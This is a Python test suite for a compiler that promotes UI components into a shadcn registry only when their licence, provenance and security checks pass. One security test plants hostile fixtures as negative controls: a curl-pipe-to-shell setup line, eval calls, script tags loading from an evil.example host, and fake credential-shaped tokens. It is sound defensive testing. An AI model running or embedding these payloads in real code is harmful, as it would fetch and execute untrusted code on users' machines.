"""Unit and planted-bug tests for the MIT-only UI Hub -> shadcn registry.json compiler.

Every gate is proven with positive controls AND planted-bug negative controls.
Sensitive fixtures are assembled dynamically so this file itself holds zero leaks.
"""

from __future__ import annotations

import hashlib
import json
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

UI_HUB_DIR = Path(__file__).resolve().parents[1]
REPO_ROOT = UI_HUB_DIR.parents[1]
PROMOTE_SCRIPT = UI_HUB_DIR / "promote.py"

sys.path.insert(0, str(UI_HUB_DIR))
import promote  # noqa: E402

VALID_SHA = "990a5dcc995de6690a4af28ad65c2cad0b2eb475"
VALID_SOURCE = "https://github.com/siso-os/great-library"


def _make_clean_item(
    item_id: str,
    *,
    licence: str = "MIT",
    source_url: str = VALID_SOURCE,
    commit_sha: str = VALID_SHA,
    dependencies: object = None,
    fonts: object = None,
    icons: object = None,
    assets: object = None,
    peer_licenses: object = None,
    code: str = "export function Demo() { return <div className='p-2'>ok</div>; }\n",
    files: object = None,
    extra: dict | None = None,
) -> dict:
    item: dict = {
        "id": item_id,
        "name": item_id,
        "type": "registry:component",
        "title": f"Component {item_id}",
        "description": f"Clean test component {item_id}",
        "licence": licence,
        "source_url": source_url,
        "commit_sha": commit_sha,
    }
    if dependencies is not None:
        item["dependencies"] = dependencies
    if fonts is not None:
        item["fonts"] = fonts
    if icons is not None:
        item["icons"] = icons
    if assets is not None:
        item["assets"] = assets
    if peer_licenses is not None:
        item["peer_licenses"] = peer_licenses
    if files is not None:
        item["files"] = files
    else:
        item["code"] = code
    if extra:
        item.update(extra)
    return item


def _write_catalog(tmp: Path, items: list[dict], filename: str = "catalog.json") -> Path:
    path = tmp / filename
    path.write_text(json.dumps({"items": items}, indent=2), encoding="utf-8")
    return path


def _run_cli(*args: str) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(PROMOTE_SCRIPT), *args],
        cwd=str(REPO_ROOT),
        capture_output=True,
        text=True,
        check=False,
    )


class CleanPromotionAndDeterminismTests(unittest.TestCase):
    def test_clean_mit_apache_isc_items_promote_with_byte_equality(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            catalog = _write_catalog(
                root,
                [
                    _make_clean_item(
                        "z-card",
                        licence="ISC",
                        commit_sha="v1.4.2",
                        dependencies=[{"name": "clsx", "version": "2.1.1", "licence": "MIT"}],
                        icons=[{"name": "lucide-react", "licence": "ISC"}],
                    ),
                    _make_clean_item(
                        "a-button",
                        licence="MIT",
                        dependencies=["clsx@2.1.1", "lucide-react@0.460.0"],
                        peer_licenses={"clsx": "MIT", "lucide-react": "ISC"},
                        fonts=[{"name": "system-sans", "licence": "CC0-1.0"}],
                        assets=[{"name": "grid-pattern", "licence": "0BSD"}],
                    ),
                    _make_clean_item(
                        "m-badge",
                        licence="Apache-2.0",
                        source_url="siso-os/great-library",
                        commit_sha="a" * 40,
                    ),
                ],
            )
            out1 = root / "out1"
            out2 = root / "out2"

            proc1 = _run_cli("--mit-only", "--source", str(catalog), "--out", str(out1), "--json")
            self.assertEqual(proc1.returncode, 0, proc1.stderr)
            proc2 = _run_cli("--mit-only", "--source", str(catalog), "--out", str(out2), "--json")
            self.assertEqual(proc2.returncode, 0, proc2.stderr)

            # Repeat-run byte equality across all three output artifacts
            for fname in ("registry.json", "all.json", "PROMOTION-RECEIPT.json"):
                b1 = (out1 / fname).read_bytes()
                b2 = (out2 / fname).read_bytes()
                self.assertEqual(b1, b2, f"{fname} differed across identical repeat runs")

            registry = json.loads((out1 / "registry.json").read_text(encoding="utf-8"))
            all_index = json.loads((out1 / "all.json").read_text(encoding="utf-8"))
            receipt = json.loads((out1 / "PROMOTION-RECEIPT.json").read_text(encoding="utf-8"))
            cli_json = json.loads(proc1.stdout)
            self.assertEqual(cli_json, receipt)

            # Validate shadcn Registry v2 top-level schema
            self.assertEqual(registry["$schema"], "https://ui.shadcn.com/schema/registry.json")
            self.assertEqual(registry["name"], "siso-great-library")
            self.assertEqual(registry["homepage"], "https://github.com/siso-os/great-library")

            # Deterministic alphabetical ordering
            names = [item["name"] for item in registry["items"]]
            self.assertEqual(names, ["a-button", "m-badge", "z-card"])

            for item in registry["items"]:
                for req in ("name", "type", "title", "description", "dependencies", "files", "meta"):
                    self.assertIn(req, item)
                meta = item["meta"]
                self.assertIn(meta["licence"], {"MIT", "Apache-2.0", "ISC"})
                self.assertTrue(meta["source"])
                self.assertTrue(meta["pin"])
                self.assertRegex(meta["sha256"], r"^[0-9a-f]{64}$")

            self.assertEqual(registry["items"][0]["dependencies"], ["clsx@2.1.1", "lucide-react@0.460.0"])
            self.assertEqual(registry["items"][2]["dependencies"], ["clsx@2.1.1"])

            # Validate all.json verdicts
            self.assertEqual(all_index["schema"], "siso.uihub-promotion-index/1")
            self.assertEqual(all_index["summary"]["total"], 3)
            self.assertEqual(all_index["summary"]["promoted"], 3)
            self.assertEqual(all_index["summary"]["refused"], 0)
            self.assertEqual(all_index["summary"]["refusal_breakdown"], {})
            self.assertTrue(all(x["verdict"] == "promoted" for x in all_index["items"]))

            # Validate PROMOTION-RECEIPT.json hashes match files on disk
            self.assertEqual(receipt["schema"], "siso.uihub-promotion-receipt/1")
            self.assertEqual(receipt["promoted_count"], 3)
            self.assertEqual(receipt["refused_count"], 0)
            self.assertEqual(receipt["refusal_breakdown"], {})
            self.assertRegex(receipt["inputs_sha256"], r"^[0-9a-f]{64}$")
            self.assertRegex(receipt["allowlist_sha256"], r"^[0-9a-f]{64}$")
            for fname in ("registry.json", "all.json"):
                actual_hash = hashlib.sha256((out1 / fname).read_bytes()).hexdigest()
                self.assertEqual(receipt["outputs_sha256"][fname], actual_hash)

    def test_all_seven_strict_permissive_spdx_licences_promote(self) -> None:
        allowed = ("MIT", "Apache-2.0", "BSD-2-Clause", "BSD-3-Clause", "ISC", "0BSD", "CC0-1.0")
        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(
                Path(td),
                [_make_clean_item(f"item-{i}", licence=spdx) for i, spdx in enumerate(allowed)],
            )
            registry, _, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual(receipt["promoted_count"], len(allowed))
            self.assertEqual(receipt["refused_count"], 0)
            self.assertEqual(len(registry["items"]), len(allowed))


class Gate1SpdxPlantedBugTests(unittest.TestCase):
    def test_mpl_2_0_item_is_hard_refused(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(Path(td), [_make_clean_item("mpl-widget", licence="MPL-2.0")])
            registry, all_index, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual(registry["items"], [])
            self.assertEqual(receipt["promoted_count"], 0)
            self.assertEqual(receipt["refused_count"], 1)
            self.assertEqual(receipt["refusal_breakdown"], {"NON_PERMISSIVE_LICENSE": 1})
            verdict = all_index["items"][0]
            self.assertEqual(verdict["verdict"], "refused")
            self.assertIn("NON_PERMISSIVE_LICENSE", verdict["reason_codes"])
            self.assertTrue(any("reference-only" in r["detail"] for r in verdict["reasons"]))

    def test_copyleft_source_available_unknown_and_missing_licences_refused(self) -> None:
        bad_cases: list[tuple[str, object]] = [
            ("fsl-al", "FSL-1.1-ALv2"),
            ("fsl-ap", "FSL-1.1-Apache-2.0"),
            ("rsal", "RSALv2"),
            ("gpl3", "GPL-3.0"),
            ("lgpl2", "LGPL-2.1"),
            ("agpl3", "AGPL-3.0"),
            ("bsl", "BSL-1.1"),
            ("busl", "BUSL-1.1"),
            ("sspl", "SSPL-1.0"),
            ("prop", "Proprietary"),
            ("unknown", "UNKNOWN"),
            ("ccby", "CC-BY-4.0"),
            ("empty", ""),
            ("missing", None),
        ]
        items = []
        for item_id, lic in bad_cases:
            obj = _make_clean_item(item_id, licence="MIT")
            if lic is None:
                del obj["licence"]
            else:
                obj["licence"] = lic
            items.append(obj)

        # Also plant conflicting licence vs license keys
        conflict = _make_clean_item("conflict-lic", licence="MIT", extra={"license": "GPL-3.0"})
        items.append(conflict)

        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(Path(td), items)
            registry, all_index, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual(registry["items"], [])
            self.assertEqual(receipt["promoted_count"], 0)
            self.assertEqual(receipt["refused_count"], len(items))
            self.assertEqual(receipt["refusal_breakdown"].get("NON_PERMISSIVE_LICENSE"), len(items))
            for row in all_index["items"]:
                with self.subTest(item=row["id"]):
                    self.assertEqual(row["verdict"], "refused")
                    self.assertIn("NON_PERMISSIVE_LICENSE", row["reason_codes"])

    def test_tampered_allowlist_containing_mpl_fails_closed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            tampered = json.loads(promote.DEFAULT_ALLOWLIST.read_text(encoding="utf-8"))
            tampered["allowed"].append("MPL-2.0")
            allowlist_path = root / "bad-allowlist.json"
            allowlist_path.write_text(json.dumps(tampered), encoding="utf-8")
            catalog = _write_catalog(root, [_make_clean_item("clean-one")])
            with self.assertRaises(promote.PromotionError):
                promote.compile_promotion(source_path=catalog, allowlist_path=allowlist_path)


class Gate2TransitiveClosurePlantedBugTests(unittest.TestCase):
    def test_mit_component_with_non_mit_dep_font_icon_or_asset_is_refused(self) -> None:
        cases = [
            _make_clean_item(
                "gsap-dep",
                dependencies=[{"name": "gsap", "version": "3.12.5", "licence": "GSAP-Standard"}],
            ),
            _make_clean_item(
                "undeclared-dep",
                dependencies=["gsap@3.12.5"],
            ),
            _make_clean_item(
                "mpl-subpkg",
                dependencies=[
                    {
                        "name": "wrapper-kit",
                        "version": "1.0.0",
                        "licence": "MIT",
                        "dependencies": [
                            {"name": "inner-mpl", "version": "2.0.0", "licence": "MPL-2.0"}
                        ],
                    }
                ],
            ),
            _make_clean_item(
                "pro-icons",
                icons=[{"name": "fontawesome-pro", "license": "Commercial"}],
            ),
            _make_clean_item(
                "non-allowlisted-font",
                fonts=[{"name": "ProprietaryDisplay", "licence": "Proprietary"}],
            ),
            _make_clean_item(
                "missing-font-licence",
                fonts=[{"name": "MysteryFont"}],
            ),
            _make_clean_item(
                "bad-asset-licence",
                assets=[{"name": "hero-illustration", "spdx": "CC-BY-4.0"}],
            ),
            _make_clean_item(
                "bad-peer-licence",
                peer_licenses={"clsx": "MIT", "hidden-mpl": "MPL-2.0"},
            ),
        ]
        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(Path(td), cases)
            registry, all_index, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual(registry["items"], [])
            self.assertEqual(receipt["promoted_count"], 0)
            self.assertEqual(receipt["refused_count"], len(cases))
            self.assertEqual(
                receipt["refusal_breakdown"].get("TRANSITIVE_LICENSE_VIOLATION"), len(cases)
            )
            for row in all_index["items"]:
                with self.subTest(item=row["id"]):
                    self.assertEqual(row["verdict"], "refused")
                    self.assertIn("TRANSITIVE_LICENSE_VIOLATION", row["reason_codes"])

    def test_intra_catalog_registry_dependency_propagates_refusal(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(
                Path(td),
                [
                    _make_clean_item("mpl-leaf", licence="MPL-2.0"),
                    _make_clean_item("mit-mid", extra={"registryDependencies": ["mpl-leaf"]}),
                    _make_clean_item("mit-top", extra={"registryDependencies": ["mit-mid"]}),
                    _make_clean_item("mit-clean"),
                ],
            )
            registry, all_index, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual([i["name"] for i in registry["items"]], ["mit-clean"])
            self.assertEqual(receipt["promoted_count"], 1)
            self.assertEqual(receipt["refused_count"], 3)
            by_name = {row["name"]: row for row in all_index["items"]}
            self.assertIn("NON_PERMISSIVE_LICENSE", by_name["mpl-leaf"]["reason_codes"])
            self.assertIn("TRANSITIVE_LICENSE_VIOLATION", by_name["mit-mid"]["reason_codes"])
            self.assertIn("TRANSITIVE_LICENSE_VIOLATION", by_name["mit-top"]["reason_codes"])


class Gate3ProvenancePlantedBugTests(unittest.TestCase):
    def test_floating_pins_short_sha_and_missing_provenance_are_refused(self) -> None:
        bad_pins = [
            ("pin-latest", "latest"),
            ("pin-main", "main"),
            ("pin-master", "master"),
            ("pin-head", "HEAD"),
            ("pin-caret", "^1.2.3"),
            ("pin-tilde", "~1.2.3"),
            ("pin-star", "*"),
            ("pin-short-sha", "abc1234"),
            ("pin-empty", ""),
            ("pin-missing", None),
        ]
        items: list[dict] = []
        for item_id, pin in bad_pins:
            obj = _make_clean_item(item_id)
            if pin is None:
                del obj["commit_sha"]
            else:
                obj["commit_sha"] = pin
            items.append(obj)

        # Missing source_url and insecure http:// source_url and bogus content_sha256
        no_source = _make_clean_item("no-source")
        del no_source["source_url"]
        items.append(no_source)
        items.append(_make_clean_item("http-source", source_url="http://github.com/org/repo"))
        items.append(_make_clean_item("bad-sha256", extra={"content_sha256": "not-a-sha256"}))

        with tempfile.TemporaryDirectory() as td:
            catalog = _write_catalog(Path(td), items)
            registry, all_index, receipt = promote.compile_promotion(source_path=catalog)
            self.assertEqual(registry["items"], [])
            self.assertEqual(receipt["promoted_count"], 0)
            self.assertEqual(receipt["refused_count"], len(items))
            self.assertEqual(receipt["refusal_breakdown"].get("UNPINNED_PROVENANCE"), len(items))
            for row in all_index["items"]:
                with self.subTest(item=row["id"]):
                    self.assertEqual(row["verdict"], "refused")
                    self.assertIn("UNPINNED_PROVENANCE", row["reason_codes"])


class Gate4PrivacyAndSecurityPlantedBugTests(unittest.TestCase):
    def test_tailnet_home_path_secrets_and_script_injection_are_refused_without_echoing(self) -> None:
        tailnet_ip = ".".join(["100", "101", "5", "9"])
        tailnet_edge = ".".join(["100", "64", "0", "1"])
        rfc1918_ip = ".".join(["192", "168", "1", "20"])
        ts_host = "box.tail1234." + "ts." + "net"
        home_path = "/" + "Users/alice/projects/secret.tsx"
        gh_token = "gh" + "p_" + "a1" * 18
        aws_key = "AK" + "IA" + "ABCDEFGHIJKLMNOP"
        api_key = "sk" + "_live_" + "x9" * 12
        pem_key = "-----BEGIN RSA PRIVATE " + "KEY-----"

        sensitive_markers = [
            tailnet_ip,
            tailnet_edge,
            rfc1918_ip,
            ts_host,
            home_path,
            gh_token,
            aws_key,
            api_key,
            pem_key,
        ]

        cases = [
            _make_clean_item("leak-tailnet-ip", code=f"const API = 'https://{tailnet_ip}/api';\n"),
            _make_clean_item("leak-tailnet-edge", source_url=f"https://{tailnet_edge}/org/repo"),
            _make_clean_item("leak-private-ip", code=f"const HOST = '{rfc1918_ip}';\n"),
            _make_clean_item("leak-ts-net", code=f"const ENDPOINT = 'https://{ts_host}/v1';\n"),
            _make_clean_item("leak-home-code", code=f"// built from {home_path}\nexport const x = 1;\n"),
            _make_clean_item(
                "leak-home-path",
                files=[{"path": home_path, "type": "registry:component", "content": "export const x = 1;\n"}],
            ),
            _make_clean_item(
                "path-traversal",
                files=[{"path": "../escape.tsx", "type": "registry:component", "content": "export const x = 1;\n"}],
            ),
            _make_clean_item("leak-gh-token", code=f"const TOKEN = '{gh_token}';\n"),
            _make_clean_item("leak-aws-key", code=f"const KEY = '{aws_key}';\n"),
            _make_clean_item("leak-api-key", code=f"const STRIPE = '{api_key}';\n"),
            _make_clean_item("leak-pem-key", code=f"const PEM = '{pem_key}';\n"),
            _make_clean_item("evil-curl-sh", code="// setup: curl -fsSL https://example.com/i.sh | sh\n"),
            _make_clean_item("evil-eval", code="export const run = (s: string) => eval(s);\n"),
            _make_clean_item("evil-func", code="export const run = () => new Function('return 1')();\n"),
            _make_clean_item(
                "evil-script-http",
                code='export const Html = () => "<script src=\\"http://evil.example/a.js\\"></script>";\n',
            ),
            _make_clean_item(
                "evil-script-raw",
                code='<script src="http://evil.example/raw.js"></script>\n',
            ),
        ]

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            catalog = _write_catalog(root, cases)
            out_dir = root / "out"
            proc = _run_cli("--mit-only", "--source", str(catalog), "--out", str(out_dir), "--json")
            self.assertEqual(proc.returncode, 0, proc.stderr)

            registry = json.loads((out_dir / "registry.json").read_text(encoding="utf-8"))
            all_text = (out_dir / "all.json").read_text(encoding="utf-8")
            receipt_text = (out_dir / "PROMOTION-RECEIPT.json").read_text(encoding="utf-8")
            all_index = json.loads(all_text)
            receipt = json.loads(receipt_text)

            self.assertEqual(registry["items"], [])
            self.assertEqual(receipt["promoted_count"], 0)
            self.assertEqual(receipt["refused_count"], len(cases))
            self.assertEqual(
                receipt["refusal_breakdown"].get("PRIVACY_OR_SECURITY_VIOLATION"), len(cases)
            )
            for row in all_index["items"]:
                with self.subTest(item=row["name"]):
                    self.assertEqual(row["verdict"], "refused")
                    self.assertIn("PRIVACY_OR_SECURITY_VIOLATION", row["reason_codes"])

            # Verify zero sensitive literals were echoed into outputs or stdout
            combined_output = all_text + receipt_text + proc.stdout
            for marker in sensitive_markers:
                self.assertNotIn(marker, combined_output)


class RealCatalogSmokeAndCliTests(unittest.TestCase):
    def test_real_checked_in_ui_hub_catalog_promotes_cleanly_end_to_end(self) -> None:
        looks_data = json.loads(
            (REPO_ROOT / "catalogs" / "ui-hub" / "looks.json").read_text(encoding="utf-8")
        )
        expected_looks = len(looks_data["looks"])
        self.assertGreaterEqual(expected_looks, 130)

        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            out1 = root / "run1"
            out2 = root / "run2"

            proc1 = _run_cli("--mit-only", "--out", str(out1), "--json")
            self.assertEqual(proc1.returncode, 0, proc1.stderr)
            proc2 = _run_cli("--mit-only", "--out", str(out2))
            self.assertEqual(proc2.returncode, 0, proc2.stderr)

            for fname in ("registry.json", "all.json", "PROMOTION-RECEIPT.json"):
                self.assertEqual((out1 / fname).read_bytes(), (out2 / fname).read_bytes(), fname)

            registry = json.loads((out1 / "registry.json").read_text(encoding="utf-8"))
            all_index = json.loads((out1 / "all.json").read_text(encoding="utf-8"))
            receipt = json.loads((out1 / "PROMOTION-RECEIPT.json").read_text(encoding="utf-8"))

            self.assertEqual(registry["$schema"], "https://ui.shadcn.com/schema/registry.json")
            self.assertEqual(registry["name"], "siso-great-library")
            self.assertEqual(registry["homepage"], "https://github.com/siso-os/great-library")
            self.assertEqual(len(registry["items"]), expected_looks)
            self.assertEqual(receipt["promoted_count"], expected_looks)
            self.assertEqual(receipt["refused_count"], 0)
            self.assertEqual(receipt["refusal_breakdown"], {})
            self.assertEqual(all_index["summary"]["promoted"], expected_looks)

            names = [item["name"] for item in registry["items"]]
            self.assertEqual(names, sorted(names))
            self.assertEqual(len(set(names)), expected_looks)
            self.assertIn("linear-app", names)
            self.assertIn("stripe", names)

            for item in registry["items"]:
                self.assertEqual(item["type"], "registry:theme")
                self.assertEqual(item["meta"]["licence"], "MIT")
                self.assertEqual(item["meta"]["source"], looks_data["from"])
                self.assertEqual(item["meta"]["pin"], looks_data["commit"])
                self.assertRegex(item["meta"]["sha256"], r"^[0-9a-f]{64}$")
                self.assertEqual(len(item["files"]), 1)
                self.assertIn(":root {", item["files"][0]["content"])

    def test_ids_filter_and_unknown_id_fail_closed(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            out_ok = root / "subset"
            proc_ok = _run_cli("--mit-only", "--ids", "linear.app,stripe", "--out", str(out_ok), "--json")
            self.assertEqual(proc_ok.returncode, 0, proc_ok.stderr)
            registry = json.loads((out_ok / "registry.json").read_text(encoding="utf-8"))
            self.assertEqual([i["name"] for i in registry["items"]], ["linear-app", "stripe"])

            out_bad = root / "missing"
            proc_bad = _run_cli("--mit-only", "--ids", "does-not-exist", "--out", str(out_bad))
            self.assertNotEqual(proc_bad.returncode, 0)

    def test_fail_on_refusal_flag_exits_nonzero_when_blocked(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            catalog = _write_catalog(
                root,
                [_make_clean_item("ok-item"), _make_clean_item("bad-item", licence="GPL-3.0")],
            )
            out_dir = root / "out"
            proc = _run_cli(
                "--mit-only",
                "--fail-on-refusal",
                "--source",
                str(catalog),
                "--out",
                str(out_dir),
            )
            self.assertEqual(proc.returncode, 1)
            receipt = json.loads((out_dir / "PROMOTION-RECEIPT.json").read_text(encoding="utf-8"))
            self.assertEqual(receipt["promoted_count"], 1)
            self.assertEqual(receipt["refused_count"], 1)


if __name__ == "__main__":
    unittest.main()
